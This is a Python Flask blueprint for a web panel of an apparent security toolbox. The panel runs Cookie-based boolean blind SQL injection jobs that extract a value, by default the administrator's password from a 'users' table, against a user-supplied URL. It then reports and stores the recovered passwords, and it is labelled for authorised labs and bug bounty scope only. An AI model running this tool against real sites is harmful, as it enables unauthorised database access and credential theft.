# -*- coding: utf-8 -*-
"""Flask blueprint for the ``布尔盲注提取`` Web tool panel."""

import threading
import time
import uuid

from flask import Blueprint, Response, jsonify, render_template, request

from ruasecbox.modules.sqli.engine import BlindInjector
from ruasecbox.web.registry import ToolMeta

TOOL_META = ToolMeta(
    slug="sqli",
    name="Cookie 布尔盲注",
    category="注入利用",
    summary="Cookie 型布尔盲注的二分法逐字符提取（注入点位于 Cookie），仅限授权靶场、SRC 范围与自建环境。",
    endpoint="sqli_web.index",
    badge="V0.1",
)

bp = Blueprint("sqli_web", __name__, url_prefix="/tools/sqli")

_JOBS: dict[str, dict] = {}
_INJECTORS: dict[str, BlindInjector] = {}
_LOCK = threading.Lock()

_MAX_JOBS = 20


def _prune() -> None:
    with _LOCK:
        if len(_JOBS) <= _MAX_JOBS:
            return
        finished = [
            (jid, job.get("finished_ts", 0))
            for jid, job in _JOBS.items()
            if job.get("status") != "running"
        ]
        finished.sort(key=lambda item: item[1])
        for jid, _ in finished[: len(_JOBS) - _MAX_JOBS]:
            _JOBS.pop(jid, None)
            _INJECTORS.pop(jid, None)


def _new_job() -> str:
    job_id = uuid.uuid4().hex[:12]
    with _LOCK:
        _JOBS[job_id] = {
            "id": job_id,
            "status": "running",
            "stage": "starting",
            "length": 0,
            "pos": 0,
            "char": "",
            "password": "",
            "requests": 0,
            "errors": 0,
            "error": "",
            "started_at": time.strftime("%H:%M:%S"),
            "finished_ts": 0.0,
        }
    _prune()
    return job_id


def _update(job_id: str, **kwargs) -> None:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is not None:
            job.update(kwargs)


def _finish(job_id: str, **kwargs) -> None:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is not None:
            job.update(kwargs)
            job["finished_ts"] = time.time()
        _INJECTORS.pop(job_id, None)


def _clamp_int(raw, default: int, low: int, high: int) -> int:
    try:
        value = int(raw)
    except (TypeError, ValueError):
        return default
    return max(low, min(high, value))


def _clamp_float(raw, default: float, low: float, high: float) -> float:
    try:
        value = float(raw)
    except (TypeError, ValueError):
        return default
    return max(low, min(high, value))


def _text(payload: dict, key: str, default: str = "") -> str:
    value = payload.get(key)
    return str(value).strip() if value is not None else default


@bp.get("/")
def index() -> str:
    return render_template("sqli.html", active_tool="sqli")


@bp.post("/api/run")
def api_run() -> tuple[Response, int] | Response:
    payload = request.get_json(silent=True) or {}

    url = _text(payload, "url")
    cookie_template = _text(payload, "cookie_template")
    if not url or not url.lower().startswith(("http://", "https://")):
        return jsonify({"error": "请填写以 http:// 或 https:// 开头的目标 URL"}), 400
    if not cookie_template:
        return jsonify({"error": "请填写 Cookie 模板"}), 400
    if "{payload}" not in cookie_template:
        return jsonify({"error": "Cookie 模板里没有找到 {payload} 占位符"}), 400

    job_id = _new_job()

    injector = BlindInjector(
        url=url,
        cookie_template=cookie_template,
        success_flag=_text(payload, "success_flag") or "Welcome back",
        table=_text(payload, "table") or "users",
        column=_text(payload, "column") or "password",
        where_clause=_text(payload, "where_clause") or "username='administrator'",
        quote=_text(payload, "quote", "'"),
        comment=_text(payload, "comment", "--;"),
        max_length=_clamp_int(payload.get("max_length"), 80, 8, 512),
        char_min=_clamp_int(payload.get("char_min"), 32, 1, 126),
        char_max=_clamp_int(payload.get("char_max"), 126, 2, 126),
        delay=_clamp_float(payload.get("delay"), 0.0, 0.0, 10.0),
        timeout=_clamp_float(payload.get("timeout"), 10.0, 1.0, 120.0),
        retries=_clamp_int(payload.get("retries"), 2, 0, 10),
        proxy=_text(payload, "proxy"),
        verbose=False,
    )
    if injector.char_max <= injector.char_min:
        return jsonify({"error": "字符码上限必须大于下限"}), 400

    with _LOCK:
        _INJECTORS[job_id] = injector

    def _worker() -> None:
        def on_progress(stage: str, data: dict) -> None:
            if stage == "length":
                _update(job_id, stage="length", length=data["length"])
            elif stage == "char":
                _update(
                    job_id,
                    stage="char",
                    pos=data["pos"],
                    char=data["char"],
                    password=data["password"],
                )

        try:
            result = injector.run(on_progress=on_progress)
            _finish(
                job_id,
                status="done",
                stage="done",
                password=result["password"],
                length=result["length"],
                requests=result["requests"],
                errors=result["errors"],
            )
        except Exception as exc:  # noqa: BLE001 - 任务线程统一兜底
            _finish(job_id, status="error", stage="error", error=str(exc))

    threading.Thread(target=_worker, daemon=True).start()
    return jsonify({"job_id": job_id})


@bp.get("/api/progress/<job_id>")
def api_progress(job_id: str) -> tuple[Response, int] | Response:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is None:
            return jsonify({"error": "任务不存在或已过期"}), 404
        snapshot = dict(job)
    return jsonify(snapshot)


@bp.post("/api/stop/<job_id>")
def api_stop(job_id: str) -> tuple[Response, int] | Response:
    with _LOCK:
        injector = _INJECTORS.get(job_id)
    if injector is None:
        return jsonify({"error": "任务不存在或已结束"}), 404
    injector.stop()
    _update(job_id, status="stopping")
    return jsonify({"ok": True})


@bp.get("/api/history")
def api_history() -> Response:
    with _LOCK:
        items = [
            {
                "id": job["id"],
                "status": job["status"],
                "password": job["password"],
                "length": job["length"],
                "requests": job["requests"],
                "started_at": job["started_at"],
            }
            for job in _JOBS.values()
            if job["status"] != "running"
        ]
    items.sort(key=lambda item: item["started_at"], reverse=True)
    return jsonify({"items": items[:10]})
